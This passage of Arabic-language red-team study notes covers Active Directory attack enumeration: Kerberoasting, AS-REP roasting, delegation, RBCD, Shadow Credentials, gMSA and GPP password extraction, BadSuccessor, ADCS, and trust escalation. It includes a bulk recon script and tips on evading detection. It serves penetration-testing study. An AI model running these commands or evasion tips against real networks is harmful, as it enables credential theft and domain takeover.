| **Local Admin / Lateral Hunting** | Sessions + `Find-*LocalAdminAccess` | 🟡 | ⬆️ قسم 🎯 Hunting فوق |
| **Child → Parent (SID History)** | Parent-Child trust + SID Filtering مطفي (IntraForest) + DA في الـ child | 🔴 | تحت ⬇️ |
| **تزوير Inter-Realm Ticket (Trust Key)** | مفتاح حساب الـ Trust (DCSync عليه) | 🔴 | تحت ⬇️ |
| **SID Filtering Bypass** (External/Forest Trust) | `SIDFilteringForestAware` / `FilteringQuarantined` مطفي | 🟡 | ⬆️ قسم Trusts فوق + نوت Trusts §3.2 |
| **RBCD عبر الـ Trust** | GenericWrite في الفورست التانية (بالـ SID مش الاسم) | 🟢 | ⬆️ قسم RBCD فوق + نوت Trusts §4️⃣ |
| **FSPs / Foreign Group Membership** | `CN=ForeignSecurityPrincipals` فيه SIDs من فورست تاني جوه جروب مميز | 🟢 | تحت ⬇️ |
| **PAM Trust / Shadow Principals** | `trustAttributes` فيه `PIM_TRUST` + أعضاء Shadow Principal | 🟢 | تحت ⬇️ |
| **عكس اتجاه الـ Trust** (بحساب الـ Trust) | حساب الـ Trust نفسه عنده كلمة سر وبياخد TGT زي أي يوزر | 🟡 | ⬆️ نوت Trusts §7️⃣ |
| **Trust Transitivity Chaining** | خريطة **كل** الـ trusts (مش بس المباشرة) | 🟢 | تحت ⬇️ |
| **DCShadow** | نفس صلاحيات DCSync + على الـ Configuration partition | 🔴 | تحت ⬇️ |
| **Zerologon** (CVE-2020-1472) | Patch level بس (مش LDAP) | 🔴 جدًا | تحت ⬇️ |

---

### لاقي حسابات الـ Kerberoasting
```powershell
# PowerView
Get-DomainUser -SPN | select samaccountname,serviceprincipalname,pwdlastset,admincount

# AD Module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName,PasswordLastSet,admincount |
  select samaccountname,ServicePrincipalName,PasswordLastSet,admincount

# LDAP filter خام (أي أداة بتفهم LDAP)
(&(objectCategory=user)(servicePrincipalName=*))

# Rubeus — إحصائيات + طلب تذاكر الحسابات المميزة بس
.\Rubeus.exe kerberoast /stats
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# من لينوكس
GetUserSPNs.py domain.local/user:'<password>' -dc-ip <DC-IP> -request
```
📌 **الشرح:** رتّب النتايج بـ `admincount=1` (يوزرز مميزين) و`pwdlastset` قديم (باسورد قديم = احتمال أضعف)، وابعد عن الـ **krbtgt** وأي computer account (الـ SPNs بتاعتها مالهاش لازمة غالبًا، هاش طويل عشوائي صعب يتفرقع).
🕵️ **OPSEC:** 🟡 طلب TGS لأكتر من SPN مرة واحدة بيعمل سبايك في Event **4769** (خصوصًا بتشفير RC4) — استخدم `/ldapfilter` عشان تستهدف بس مش تضرب كل الـ SPNs مرة واحدة.
📎 **الاستغلال (فرقعة الهاش):** نوت [AD-Privilege-Escalation](AD-Privilege-Escalation.md).

---

### لاقي حسابات الـ ASREPRoasting
```powershell
# PowerView
Get-DomainUser -PreauthNotRequired | select samaccountname

# AD Module
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth | select samaccountname

# LDAP filter خام
(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))

# Rubeus
.\Rubeus.exe asreproast /nowrap

# من لينوكس — من غير أي credentials لو معاك قائمة يوزرنيمز بس
GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -dc-ip <DC-IP>
```
📌 **الشرح:** اليوزر لازم يكون عليه flag **"Do not require Kerberos preauthentication"**. ميزة الهجوم ده إنك تقدر تجرّبه **من غير أي credentials خالص** لو معاك قائمة يوزرنيمز بس (`-usersfile` + `-no-pass`).
🕵️ **OPSEC:** 🟢/🟡 أهدى من Kerberoasting شوية، لكن لسه بيعمل Event **4768** (AS-REQ) وممكن يتلاحظ لو اتعمل على دفعة كبيرة من اليوزرات مرة واحدة.
📎 **الاستغلال:** نوت [AD-Privilege-Escalation](AD-Privilege-Escalation.md).

---

### لاقي أجهزة الـ Unconstrained Delegation
```powershell
# PowerView
Get-DomainComputer -Unconstrained | select dnshostname

# AD Module
Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation | select dnshostname

# LDAP filter خام
(userAccountControl:1.2.840.113556.1.4.803:=524288)
```
📌 **الشرح:** أي Computer عليه الـ flag ده (**ما عدا الـ DCs نفسها**، اللي دايمًا Unconstrained افتراضيًا وده طبيعي) هدف ممتاز: لو حصله logon من Domain Admin، أو خليته يعمل auth ليك بإجبار (**PrinterBug / PetitPotam** coercion)، هتلاقي TGT كامل متخزن في ذاكرته.
🕵️ **OPSEC:** 🟢 الاستعلام نفسه هادي جدًا، لكن الـ coercion اللي بعده 🔴 وملحوظ.
📎 **الاستغلال:** نوت [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md).

---

### لاقي الـ Constrained Delegation
```powershell
# PowerView
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth
# أو عام (من غير فرق user/computer)
Get-DomainObject -LDAPFilter '(msDS-AllowedToDelegateTo=*)' | select samaccountname,msDS-AllowedToDelegateTo,useraccountcontrol

# AD Module
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo,useraccountcontrol
```
📌 **الشرح:** لو الـ attribute اتعبّى، شوف بت **`TRUSTED_TO_AUTH_FOR_DELEGATION`** (`0x1000000`/16777216) في الـ `userAccountControl`: موجود ← **Protocol Transition** مفعّل (تقدر تعمل S4U2Self من غير ما تحتاج تيكت حقيقي لليوزر الهدف). مش موجود ← محتاج تيكت المستخدم الأصلي الأول قبل S4U2Proxy.
🕵️ **OPSEC:** 🟢 الإنومريشن هادي.
📎 **الاستغلال:** نوت [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md).

---

### تجهيز هجوم RBCD
```powershell
# هل أنا/جروبي عندي GenericWrite أو GenericAll على أي Computer؟
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match 'GenericWrite|GenericAll|WriteProperty' }

# لو هتعمل حساب جهاز وهمي: اتأكد إن MachineAccountQuota مش صفر
# PowerView
Get-DomainObject -Identity (Get-NetDomain) -Properties ms-DS-MachineAccountQuota
# AD Module
Get-ADObject (Get-ADDomain).DistinguishedName -Properties ms-DS-MachineAccountQuota
```
📌 **الشرح:** RBCD نادرًا ما تلاقيه **جاهز** (`msDS-AllowedToActOnBehalfOfOtherIdentity` متعبّى مسبقًا) — إنت بتدوّر على **إمكانية إنك تعمله بنفسك**: صلاحية GenericWrite/GenericAll على جهاز هدف + حساب (موجود، أو computer account جديد تعمله بنفسك لو `MachineAccountQuota > 0`، الافتراضي 10) تتحكم فيه.
🕵️ **OPSEC:** 🟢 الفحص هادي، كتابة الـ attribute نفسها 🟡 (Event **4742**).
📎 **الاستغلال:** نوت [AD-Kerberos-Delegation](AD-Kerberos-Delegation.md) و[AD-Lateral-Movement](AD-Lateral-Movement.md) (RBCD عبر trust).

---

### لاقي فرص الـ Shadow Credentials
```powershell
# فوق في قسم ACLs: أي GenericWrite/GenericAll على user أو computer كفاية
# هل حد زرع مفتاح already؟
Get-DomainUser -Properties msDS-KeyCredentialLink | ? { $_.'msDS-KeyCredentialLink' } | select samaccountname

# Whisker — سرد/إضافة المفاتيح
.\Whisker.exe list /target:<user_or_computer>
```
📌 **الشرح:** أي GenericWrite/GenericAll على يوزر أو جهاز = تقدر تزرع له "مفتاح" (`msDS-KeyCredentialLink`) وتاخد TGT بـ PKINIT **من غير ما تعرف أو تغيّر الباسورد** (أهدى بكتير من Reset Password). محتاج الدومين يكون **Functional Level 2016+** أو عنده أي **Enterprise CA** شغالة (PKINIT محتاج شهادة).
🕵️ **OPSEC:** 🟡 كتابة الـ attribute بتعمل Event **5136**، وMDI بيراقب طلبات PKINIT غير العادية.
📎 **التفاصيل:** [AD-Domain-Persistence](AD-Domain-Persistence.md) و[AD-Privilege-Escalation](AD-Privilege-Escalation.md).

---

### لاقي الـ gMSA ومين يقدر يقرا باسوردها
```powershell
# PowerView — كل الـ gMSA في الدومين
Get-DomainObject -LDAPFilter '(objectClass=msDS-GroupManagedServiceAccount)' -Properties samaccountname,distinguishedname,msds-groupmsamembership

# AD Module — مين مسموح له يسحب الباسورد (PrincipalsAllowedToRetrieveManagedPassword)
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword |
  select Name,PrincipalsAllowedToRetrieveManagedPassword

# سحب الباسورد فعليًا (لو إنت/جهازك ضمن المسموح لهم)
# من لينوكس
GMSADumper.py -u user -p '<password>' -d domain.local -l <DC-IP>

# PowerShell — DSInternals
Get-ADServiceAccount gmsa01 -Properties 'msDS-ManagedPassword' |
  Get-ADMSAPassword | ConvertTo-NTHash
```
📌 **الشرح:** الـ gMSA عبارة عن حساب سيرفس باسورده **بيتغيّر تلقائي كل 30 يوم** وبتتخزّن السماحية "مين يقدر يقراه" في `PrincipalsAllowedToRetrieveManagedPassword` — عادةً جروب أو computer account معيّن (مثلاً السيرفرات اللي شغالة عليها السيرفس). لو حصلت على **أي حساب من المسموح لهم** (يوزر في الجروب، أو Local System على أي جهاز من الـ list)، تقدر تسحب باسورد الـ gMSA نفسك وتستخدمه بدل ما تحتاج NTDS.dit.
🕵️ **OPSEC:** 🟢 قراءة الـ attribute LDAP عادية. سحب الباسورد كمبدأ مسموح به هادي كمان (عملية طبيعية للحسابات المصرّح لها)، لكن سحبها من مكان/يوزر غير معتاد ممكن يلفت نظر أي behavior analytics.
📎 ما فيش نوت استغلال منفصلة — لو سحبت الباسورد استخدمه زي أي NTLM hash عادي (Pass-the-Hash، أو Kerberos مباشرةً).

---

### وراثة صلاحيات حساب تاني بالكامل (dMSA / BadSuccessor)
```powershell
# هل عندي CreateChild لـ dMSA على أي OU في الدومين؟ (ده السؤال المهم)
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs |
  ? { $_.ObjectAceType -eq 'msDS-DelegatedManagedServiceAccount' -and $_.ActiveDirectoryRights -match 'CreateChild' } |
  select ObjectDN,@{N='Identity';E={ConvertFrom-SID $_.SecurityIdentifier}},ActiveDirectoryRights

# أي dMSA متعمولة بالفعل في الدومين، وهي بتوّرث صلاحيات مين
Get-ADServiceAccount -Filter {ObjectClass -eq 'msDS-DelegatedManagedServiceAccount'} -Properties msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState |
  select Name,msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState

# لازم فيه على الأقل DC واحد ويندوز سيرفر 2025 (schema بتاع dMSA) عشان النوع ده يكون موجود أصلًا
Get-ADDomainController -Filter * | select Name,OperatingSystem
```
📌 **الشرح:** dMSA نوع حسابات جديد (Windows Server 2025) معمول عشان "يورث" صلاحيات حساب قديم وقت الـ migration، عن طريق ربطه بالحساب القديم في `msDS-ManagedAccountPrecededByLink` مع `msDS-DelegatedMSAState` في حالة "اترحّل". ثغرة **BadSuccessor** (اكتشفتها Akamai – Yuval Gordon، مايو 2025): أي حد عنده صلاحية `CreateChild` لنوع الـ object ده على **أي OU في الدومين كله** (حتى OU فاضية مالوش لازمة تبان خطيرة) يقدر يعمل dMSA جديدة ويربطها بـ **أي يوزر موجود يختاره هو** (زي Domain Admin) من غير ما يعمل migration حقيقي — والـ KDC بيصدّق الربط ده ويدّي الـ dMSA (اللي الـ attacker بيتحكم فيها لإنه هو اللي عملها) كل صلاحيات وعضويات جروبات الحساب الأصلي. يعني صلاحية "إنشاء object" العادية اللي كتير Admins بيدّوها من غير تفكير = طريق مباشر لـ Domain Admin.
🕵️ **OPSEC:** 🟡 إنشاء الـ object وتعديل الـ links بيعمل Events **5137/5136** — التقنية حديثة نسبيًا (نُشرت 2025) فأدوات الكشف لسه بتتحدّث، فمتعتمدش إنها "هتعدي من غير أي أثر".
📎 ما فيش نوت استغلال منفصلة لسه — المتطلب الأساسي هو إيجاد الـ CreateChild delegation ده (غالبًا من تفويض OU قديم نسيه حد).

---

### باسوردات GPP القديمة (cpassword)
```powershell
# يدوي: دور في SYSVOL على ملفات XML فيها cpassword
Get-ChildItem "\\<domain>\SYSVOL\<domain>\Policies" -Recurse -Include *.xml -ErrorAction SilentlyContinue |
  Select-String "cpassword" | select Path,LineNumber

# PowerSploit
Get-GPPPassword
Get-GPPAutologon
```
📌 **الشرح:** قديمًا GPO كانت بتخزن باسوردات (Local Admin، Scheduled Tasks، Drive Mappings، Autologon) مشفّرة بمفتاح **AES ثابت نشرته Microsoft نفسها** — أي Domain User عنده قراءة على SYSVOL (كل اليوزرز افتراضيًا) يقدر يفك تشفيرها فورًا. باتش 2014 بيمنع **الإنشاء الجديد** بس مش بيمسح الملفات القديمة.
🕵️ **OPSEC:** 🟢 قراءة SYSVOL عادية جدًا، كل يوزر بيعملها يوميًا.
📎 لو لقيت `cpassword`، فكّه بـ `gpp-decrypt <string>` (Linux) أو المفتاح المنشور مباشرةً — مفيش نوت مخصصة ليها لإنها خطوة واحدة بس.

---

### فحص الـ AdminSDHolder (Backdoor محتمل)
```powershell
# PowerView
Get-DomainObjectAcl -SearchBase "CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local" -ResolveGUIDs

# AD Module
(Get-Acl "AD:\CN=AdminSDHolder,CN=System,$((Get-ADDomain).DistinguishedName)").Access
```
📌 **الشرح:** الـ Object ده بيحدد صلاحيات الجروبات المحمية (Domain/Enterprise Admins..) وبينتشر عليهم تلقائيًا كل ساعة (SDProp). لو لقيت ACE غريبة هنا (يوزر عادي عنده GenericAll مثلاً) يبقى دي **persistence backdoor** مزروعة من قبلك أو من حد تاني.
🕵️ **OPSEC:** 🟢 القراءة هادية، الكتابة عليه 🔴 وملحوظة جدًا لأي دفاع بيراقب.
📎 **استخدامها كـ Persistence:** نوت [AD-Domain-Persistence](AD-Domain-Persistence.md).

---

### إنومريشن ثغرات الـ ADCS (ESC1 وأخواتها)
```powershell
# Certify (ويندوز)
.\Certify.exe find /vulnerable

# Certipy (لينوكس) — بيصنّف ESC1-ESC16 تلقائي
certipy find -u user@domain.local -p '<password>' -dc-ip <DC-IP> -vulnerable -stdout
```
📌 **الشرح:** دوّر على CA Templates فيها **`ENROLLEE_SUPPLIES_SUBJECT`** + Enroll rights ليوزرز عاديين (ESC1)، أو manager approval مطفي مع EKU خطير، أو صلاحيات خطيرة على الـ CA نفسه. القسم ده إنومريشن بس — الشرح الكامل لكل ESC وطريقة الاستغلال هيبقى في **نوت ADCS مخصصة لاحقًا** (لسه مش دلوقتي)، بس كده تبقى عارف سطح الهجوم موجود ولا لأ.
🕵️ **OPSEC:** 🟡 `certipy find` من غير `-vulnerable` بيعمل LDAP + RPC calls كتير على الـ CA.
📎 **مثال عابر للـ Forest موجود فعلًا:** قسم 3.3 في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### الترقية من الـ Child لـ الـ Parent (SID History)
```powershell
# 1) هل أنا في Child domain وفيه trust لـ Parent/Root؟
Get-DomainTrust | ?{$_.TrustType -match 'ParentChild|TreeRoot' -and $_.TrustDirection -eq 'Bidirectional'}

# 2) تأكيد مهم: الـ trust ده IntraForest ← SID Filtering مش شغال عليه افتراضيًا
Get-ADTrust -Filter 'IntraForest -eq $true'

# 3) الـ SIDs اللي هتحتاجهم: SID الدومين بتاعي + SID جروب Enterprise Admins في الـ Root
Get-DomainSID                                   # SID الـ Child
Get-DomainSID -Domain <root-domain>             # SID الـ Root (لعمل RID 519 بتاعه)
```
📌 **الشرح:** الهجوم ده بيحصل بس لو إنت فعلًا **Domain Admin جوه الـ child domain** (precondition أساسي). بما إن كل الـ trusts جوه نفس الـ **Forest** (Parent-Child و Tree-Root) **ما بيتعملهاش SID Filtering**، أي تذكرة فيها SID History بتاع **Enterprise Admins** (RID `519` في الـ Root) هتتقبل في أي دومين تاني بالـ Forest. طريقتين: (أ) لو معاك `krbtgt` بتاع الـ child ← Golden/Diamond Ticket بـ ExtraSids = RID 519 الروت. (ب) لو معاك بس مفتاح حساب الـ Trust ← تزوير inter-realm ticket (تفصيل في القسم الجاي).
🕵️ **OPSEC:** 🔴 استخدام تذكرة فيها SID History لجروب الـ Forest Root من دومين تاني بيعمل Event **4769** غريب + alert شبه مؤكد من أي أداة كشف محترمة (ده أشهر trust attack في CRTP/CRTE، ومعظم البيئات بقت بتراقبه).
📎 **الاستغلال الكامل خطوة بخطوة:** قسم 2️⃣ (2.1 Trust Key، 2.2 krbtgt، 2.3 Unconstrained Delegation) في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### تزوير Inter-Realm Ticket (مفتاح حساب الـ Trust)
```powershell
# حساب الـ Trust نفسه Object عادي جوه AD — اسمه بيبان بعلامة $ في الآخر زي computer account
Get-DomainObject -LDAPFilter '(&(objectClass=user)(cn=*$))' -Properties samaccountname,useraccountcontrol | ?{$_.useraccountcontrol -band 0x800}  # INTERDOMAIN_TRUST_ACCOUNT

# أو أبسط: اسم حساب الـ trust = اسم الدومين التاني نفسه
Get-DomainUser -Identity "<OTHER-DOMAIN>$"

# لو معاك DA (أو DCSync rights) في أي طرف من الاتنين ← اسحب مفتاح الحساب ده
# (نفس أمر DCSync العادي فوق، بس مستهدف بيه samaccountname الحساب ده بالتحديد)
```
📌 **الشرح:** كل trust (جوه الفورست أو عبر فورست) ليه **حساب خاص بيه** (`INTERDOMAIN_TRUST_ACCOUNT`) بمفتاح (NTLM/AES) بيتخزن في الطرفين — ده اللي بيبني عليه الـ **inter-realm TGT** وقت أي referral عادي. لو سحبت المفتاح ده (DCSync على حساب الـ trust، مش على كل الدومين)، تقدر تزوّر inter-realm TGT بنفسك (تذكرة referral مزوّرة) وتتخطى الـ Kerberos الطبيعي تمامًا — بديل لـ Golden Ticket لما مالكش `krbtgt` بس عندك وصول لحساب الـ trust. الطريقة دي بتشتغل سواء الـ trust جوه الفورست (قسم اللي فات) أو trust خارجي.
🕵️ **OPSEC:** 🔴 DCSync على أي حساب (حتى لو مش كل الدومين) بيعمل Event **4662** على `DS-Replication-Get-Changes`، وتزوير inter-realm ticket بيبان كـ anomaly لأي أداة MDI/ATA.
📎 **الاستغلال الكامل:** قسم 2.1 و 3.1 في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### لاقي FSPs (Foreign Security Principals) في جروبات مميزة
```powershell
# PowerView
Get-DomainObject -SearchBase "CN=ForeignSecurityPrincipals,$((Get-NetDomain).distinguishedname)"
Get-DomainGroup -MemberIdentity "<SID-من-فورست-تاني>"   # الجروب ده عضو في أنهي جروبات محلية

# AD Module
Get-ADObject -SearchBase "CN=ForeignSecurityPrincipals,$((Get-ADDomain).DistinguishedName)" -Filter *

# فك الـ SID لاسم (لو الدومين التاني وصول ليك)
ConvertFrom-SID <SID>
```
📌 **الشرح:** لما يوزر/جروب من دومين تاني (عبر trust) يتضاف لجروب عندك، AD بيعمل له "ظل" (shadow object) جوه `CN=ForeignSecurityPrincipals` باسمه بس SID الأصلي. لو لقيت FSP جوه جروب مميز (Domain Admins، Administrators المحلي، ...) يبقى فيه يوزر من دومين/فورست تاني ليه صلاحية عندك — اتجاه هجوم مباشر لو قدرت توصل لذلك الحساب في دومينه الأصلي.
🕵️ **OPSEC:** 🟢 قراءة LDAP عادية.
📎 **إنومريشن تفصيلي خطوة بخطوة + خلفية الـ Groups:** قسم 5️⃣ في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### فحص الـ PAM Trust (Bastion / Red Forest)
```powershell
# هل فيه trust من نوع PAM مربوط؟ (trustAttributes بت PIM_TRUST = 0x400)
Get-DomainTrust | ?{([int]$_.TrustAttributes -band 0x400)}

# AD Module موازي
Get-ADTrust -Filter * | ?{$_.TrustAttributes -band 0x400}

# أعضاء الـ Shadow Principals (على الـ bastion forest نفسه)
Get-ADObject -SearchBase "CN=Shadow Principal Configuration,CN=Services,CN=Configuration,$((Get-ADDomain).DistinguishedName)" -Filter * -Properties msDS-ShadowPrincipalSid,member
```
📌 **الشرح:** الـ PAM Trust (Bastion/Red Forest) معمول أصلًا عشان الـ Tier-0 admins يستخدموا حسابات مؤقتة من فورست منفصل ومعزول. **Shadow Principals** هما الحيلة: object جوه الـ bastion forest بيحمل SID جروب حساس من الفورست الإنتاجي (`msDS-ShadowPrincipalSid`)، فأي عضو فيه بياخد نفس صلاحيات الجروب ده **من غير ما يتحط فعليًا جوه الجروب الحقيقي**. لو إنت عضو في Shadow Principal، تدخل على الإنتاج مباشرة بنفس صلاحياته.
🕵️ **OPSEC:** 🟢 القراءة هادية؛ استخدام التذكرة الناتجة للدخول على الإنتاج فعليًا 🟡 (بيبان كـ auth عادي من الـ bastion لكن MDI بيربط الاتنين لو مهيّأ صح).
📎 **الاستغلال الكامل:** قسم 6️⃣ في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### ابني خريطة الـ Trust Transitivity (مش بس الاتصال المباشر)
```powershell
# كل الـ trusts من كل دومين تقدر توصله، مش بس دومينك
Get-DomainTrust -Domain domain1.local
Get-DomainTrustMapping                       # بيدور recursive على كل الـ trusts اللي يقدر يوصلها

# AD Module (دومين واحد بس، كرّرها يدويًا لكل دومين تلاقيه)
Get-ADTrust -Filter * -Server domain1.local
```
📌 **الشرح:** تذكرة الـ Kerberos بتعدي عبر trusts متعددة لو كانت كلها **transitive** (زي Child→Root→External في نفس السلسلة)، حتى لو مفيش trust مباشر بين أول وآخر دومين. يعني ممكن توصل لدومين D مش بتاعك ولا ليه trust مباشر مع دومينك، لكن عن طريق A→B→C→D (كل وحدة فيهم transitive) تقدر تعمل referral من واحدة للتانية لحد ما توصل. ارسم خريطة كل الـ trusts اللي تقدر توصلها (`Get-DomainTrustMapping` بيعمل كده تلقائي) قبل ما تفترض إن مفيش طريق للهدف.
🕵️ **OPSEC:** 🟢 استعلامات LDAP عادية، بس `Get-DomainTrustMapping` بيضرب كذا دومين ورا بعض (صاخب نسبيًا لو الشبكة كبيرة).
📎 **مثال كامل (Child → External → Child تاني):** قسم 8️⃣ في نوت [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md).

---

### متطلبات DCShadow
📌 **الشرح:** مش إنومريشن LDAP تقليدي — محتاج تكون DA أو عندك نفس صلاحيات DCSync (`DS-Replication-Get-Changes[-All]`) **+** صلاحية تسجيل Object جديد كـ "DC" مؤقت على الـ **Configuration partition** (`CN=Configuration,DC=...`). افحص صلاحياتك هناك بنفس طريقة فحص DCSync فوق، بس على الـ Configuration partition مش جذر الدومين.
🕵️ **OPSEC:** 🔴 بتعمل نفسك Domain Controller مؤقت (RPC services جديدة) — أدوات حديثة وMDI بيكتشفوه رغم إنه بيتجاوز logs الـ replication العادية.
📎 **التفاصيل:** نوت [AD-Domain-Persistence](AD-Domain-Persistence.md).

---

### فحص Zerologon (CVE-2020-1472)
📌 **الشرح:** ثغرة في بروتوكول **Netlogon** مش في الـ LDAP — مفيش حاجة "تنومريها" غير إنك تتأكد من **الباتش** (`KB4556836` فما بعده = متصلّح).
⚠️ **تحذير أمان:** استغلالها بيرسّت باسورد حساب الـ DC نفسه (`DC$`) لصفر — ده **بيكسر الـ domain trust بتاع الـ DC** لو ما اتعملوش reset صح بعدها بمعرفة كاملة لإيه اللي بيحصل. ما تستخدمهاش إلا في لاب معزول مملوك/مرخّص لك فيه رسميًا بالكامل، ومتجربهاش على أي بيئة إنتاج خالص.
🕵️ **OPSEC:** 🔴🔴 — مدمّرة لو اتعملت غلط أو على بيئة مش بتاعتك.

---

# 📝 سكريبت Recon سريع (All-in-one)

📌 **الفكرة:** أول ما تدخل كـ يوزر عادي، شغّل البلوك ده (جوه **InviShell** + PowerView محمّل) عشان يجمّع أهم المعلومات في ملفات جوه فولدر `Enum\` ← تذاكرها offline بدل ما تفضل تضرب queries على الـ DC. ده نسخة متحسّنة ومصلّحة من سكريبت enumeration شائع.

```powershell
# جهّز الجلسة والفولدر
$host.ui.RawUI.WindowTitle = "$env:computername $env:username"
New-Item -ItemType Directory -Force -Path .\Enum | Out-Null

# الدومين والـ trusts
Get-Domain | select Forest,Name,DomainControllers | Format-List | Out-File .\Enum\Domain.txt
Get-ADTrust -Filter * | select Source,Target,Direction,TrustType,TGTDelegation,TrustAttributes,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined | Out-File .\Enum\Trusts.txt

# اليوزرز (بالـ description – ساعات فيها باسوردات) والجروبات المهمة
Get-DomainUser | select samaccountname,description | Out-File .\Enum\Users-Descriptions.txt
Get-DomainUser | select -Expand samaccountname | Out-File .\Enum\Users.txt
Get-DomainGroupMember 'Domain Admins' -Recurse | select MemberName | Out-File .\Enum\DomainAdmins.txt
Get-DomainGroupMember 'Enterprise Admins' -Recurse -Domain (Get-Domain).Forest.RootDomain 2>$null | select MemberName | Out-File .\Enum\EnterpriseAdmins.txt

# مين عنده DCSync (Replication rights) على الدومين
Get-ObjectAcl -ResolveGUIDs | ? { $_.ObjectAceType -like "*DS-Replication-Get-Changes*" } |
  select ObjectDN, @{N='Identity';E={ConvertFrom-SID $_.SecurityIdentifier}}, SecurityIdentifier, ActiveDirectoryRights, ObjectAceType |
  Out-File .\Enum\DCSync-Rights.txt

# الأجهزة ← قائمة نظيفة (trim + شيل الفاضي) لاستخدامها في الـ hunting
Get-DomainComputer | select -Expand dnshostname |
  ForEach-Object { $_.Trim() } | Where-Object { $_ } |
  Set-Content -Encoding ascii .\Enum\servers.txt

# الـ shares اللي ليك وصول عليها + مين فين (sessions) + فين إنت local admin
$computers = Get-Content .\Enum\servers.txt
Find-DomainShare -CheckShareAccess -ComputerName $computers | Out-File .\Enum\Shares.txt
Invoke-SessionHunter -NoPortScan -RawResults -Targets .\Enum\servers.txt | select Hostname,UserSession,Access | Out-File .\Enum\Sessions.txt
Find-PSRemotingLocalAdminAccess -Verbose | Out-File .\Enum\PSRemoting-LocalAdmin.txt

# أنا مين؟ (الجروبات بتاعتي + صلاحياتي على الـ objects)
Get-DomainUser -Identity $env:username | select * | Out-File .\Enum\ME.txt
Get-DomainGroup -MemberIdentity $env:username | select name | Out-File -Append .\Enum\ME.txt
Invoke-ACLScanner -ResolveGUIDs | ? { $_.IdentityReferenceName -match 'StudentUsers' } | Out-File -Append .\Enum\ME.txt
```

📌 **أهم التصليحات اللي عملتها على السكريبت الأصلي:**
- `SIDFilteringForestAware,SID,FilteringQuarantined` كان **مكسور** (اسم الخاصية اتقسم) ← الصح **`SIDFilteringQuarantined`** (خاصية واحدة).
- `Get-NetDomain` / `Get-NetGroupMember` (أسامي PowerView قديمة) ← **`Get-Domain`** / **`Get-DomainGroupMember`**.
- سلسلة الملفات المتعرّجة (`cp.txt` → `cp2.txt` → `servers.txt` مع `rm .\Enmrations\...` اللي فيها typo) ← **pipeline واحد نضيف** (`trim` + شيل الفاضي + `Set-Content ascii`).
- الفولدر توحّد لـ **`.\Enum\`** (الأصلي كان `Enumrations` و `Enmrations` – اتنين مكتوبين غلط ومختلفين).
- ضفت **Enterprise Admins** و قائمة `servers.txt` بـ `dnshostname` (بدل `cn`) عشان الـ hunting يشتغل على أسماء كاملة.

🕵️ **OPSEC:** 🟡 السكريبت بيضرب queries كتير بسرعة ← لو عايز أهدى، شغّله على دفعات أو استخدم AD Module / ADWS (قسم 4️⃣). الـ `Find-DomainShare` و `Invoke-SessionHunter` بيلمسوا أجهزة كتير (صاخب نسبيًا).

